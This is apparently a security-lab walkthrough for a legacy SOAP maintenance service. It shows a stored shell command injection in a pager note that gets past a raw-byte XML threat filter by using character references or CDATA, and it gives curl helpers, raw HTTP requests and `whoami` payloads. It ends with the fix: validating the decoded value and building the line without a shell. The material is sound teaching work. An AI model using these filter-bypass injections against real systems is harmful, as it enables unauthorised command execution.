# Walkthrough — Legacy agent service: a maintenance note past the XML filter

**Account:** `marcus.chen` (Operator) · **API:** SOAP 1.1, `http://127.0.0.1:8480/soap/MaintenanceWindows` ·
**Worker:** `maint-agent-02` (Debian, `/bin/sh` = dash)

## 1. Read the WSDL

1. Copy your API key from **Developers** and fetch the WSDL:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...
   export NX=http://127.0.0.1:8480
   curl -s "$NX/soap/MaintenanceWindows?wsdl"
   ```

   - `ScheduleWindow(hostName, start, minutes, note)` books a window; `note` is "one line for the on-call
     engineer … sent to the pager when the window opens";
   - `ListWindows` lists the booked windows; `RunWindow(windowId)` opens one now and returns the `notification`;
   - the documentation says requests pass an "XML threat protection rule set" first.

## 2. Use the service normally

2. A helper for the three operations (the body is passed as the argument):

   ```bash
   maint() {   # maint <operation> <body XML>
     curl -s -H 'Content-Type: text/xml; charset=utf-8' \
       -H "SOAPAction: \"urn:nexaops:agent:maintenance:v1/$1\"" --data-binary @- "$NX/soap/MaintenanceWindows" <<EOF
   <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaops:agent:maintenance:v1">
     <soapenv:Header>
       <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
         <wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username>
           <wsse:Password Type="PasswordText">$NEXAOPS_API_KEY</wsse:Password></wsse:UsernameToken>
       </wsse:Security>
     </soapenv:Header>
     <soapenv:Body>$2</soapenv:Body>
   </soapenv:Envelope>
   EOF
   }
   book() {    # book <note as XML text>
     maint ScheduleWindow "<t:ScheduleWindow><hostName>web-01.nexaops.internal</hostName>
       <start>2026-12-12T22:00:00Z</start><minutes>60</minutes><note>$1</note></t:ScheduleWindow>"
   }
   book 'Kernel patching (CHG-4502), drain first'                    # <id>1004</id>
   maint RunWindow '<t:RunWindow><windowId>1004</windowId></t:RunWindow>'
   ```

   `RunWindow` answers `status` `open`, `alertsMuted` `true` and the pager line in `notification`:
   `Maintenance web-01.nexaops.internal 2026-12-12T22:00:00Z (60 min): Kernel patching (CHG-4502), drain first`.

## 3. Meet the filter

3. Try shell characters in a note:

   ```bash
   book 'x";whoami;"'
   ```

   `soap:Client` fault: "The request was blocked by XML threat protection." with the detail "Rule 932-SHELL:
   shell metacharacter ';' in the request body." `|`, `&&`, backticks and `$(` are refused the same way.

4. The rule reads the **raw bytes** of the request. The application reads the **parsed XML**. In XML, any
   character can be written as a character reference: `;` is `&#x3b;`, `|` is `&#x7c;`, `` ` `` is `&#x60;`,
   `$` is `&#x24;`. Book the same note encoded:

   ```bash
   book 'x"&#x3b;whoami&#x3b;"'                                       # <id>1005</id>
   maint ListWindows '<t:ListWindows/>'
   ```

   No fault this time, and `ListWindows` shows the decoded note `x";whoami;"`: the rule skips references (so
   that escaped markup such as `&lt;` does not raise false alarms) and the parser decodes them afterwards.
   A CDATA section works too: `<note><![CDATA[x";whoami;"]]></note>`. Nothing has run yet: the note is only
   stored.

## 4. Execute the objective

5. Open the window:

   ```bash
   maint RunWindow '<t:RunWindow><windowId>1005</windowId></t:RunWindow>'
   ```

   The agent builds `printf "%s\n" "Maintenance web-01.nexaops.internal … (60 min): x";whoami;""` for `/bin/sh`:
   the note's `"` closes the quoted text, `;` starts `whoami`, and the trailing `""` is an empty word.
   `notification` now holds two lines, the second one `svc-agent`. `x&#x24;(whoami)` (command substitution,
   which also works inside the double quotes) and `x"&#x7c;whoami #` work as well.

The two requests as raw HTTP:

```http
POST /soap/MaintenanceWindows HTTP/1.1
Host: 127.0.0.1:8480
Content-Type: text/xml; charset=utf-8
SOAPAction: "urn:nexaops:agent:maintenance:v1/ScheduleWindow"

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaops:agent:maintenance:v1">
  <soapenv:Header>
    <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
      <wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username>
        <wsse:Password Type="PasswordText">nxo_live_...</wsse:Password></wsse:UsernameToken>
    </wsse:Security>
  </soapenv:Header>
  <soapenv:Body>
    <t:ScheduleWindow><hostName>web-01.nexaops.internal</hostName><start>2026-12-12T22:00:00Z</start>
      <minutes>60</minutes><note>x"&#x3b;whoami&#x3b;"</note></t:ScheduleWindow>
  </soapenv:Body>
</soapenv:Envelope>
```

```http
POST /soap/MaintenanceWindows HTTP/1.1
Host: 127.0.0.1:8480
Content-Type: text/xml; charset=utf-8
SOAPAction: "urn:nexaops:agent:maintenance:v1/RunWindow"

<soapenv:Envelope …same header…>
  <soapenv:Body><t:RunWindow><windowId>1005</windowId></t:RunWindow></soapenv:Body>
</soapenv:Envelope>
```

## How completion is detected

`whoami` on the worker is an audit wrapper: it records the call and the request it belongs to. The Academy marks
the lab solved when `maint-agent-02` reports a `whoami` execution inside a `maintenance.run` operation in
vulnerable mode — the opening of the stored window, not the `ScheduleWindow` call that stored it. Resetting the
lab restores the three original windows and empties the pager outbox.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure** (the reset restores the original windows).
2. Booking `Kernel patching (CHG-4502), drain first` and opening it still work.
3. Booking `x"&#x3b;whoami&#x3b;"` now gets a `soap:Client` fault, "note may only contain letters, digits,
   spaces and . , : / ( ) # @ + _ -", and a note stored earlier in vulnerable mode is refused again when its
   window is opened.

## Why the fix works

```python
NOTE_RE = re.compile(r"[A-Za-z0-9 .,:/()#@+_-]{0,200}")
if not NOTE_RE.fullmatch(note):                       # the decoded note, when it is stored and when it is used
    raise UserError(NOTE_MESSAGE)
line = f"Maintenance {host} {start} ({minutes} min): {note}"   # built in Python, no shell
```

The check runs on the decoded value the worker actually uses, so the way the note was encoded in transit no
longer matters, and the pager line is built without a shell at all. A raw-body filter can only ever be a
second line of defence: it does not see what the parser will produce.
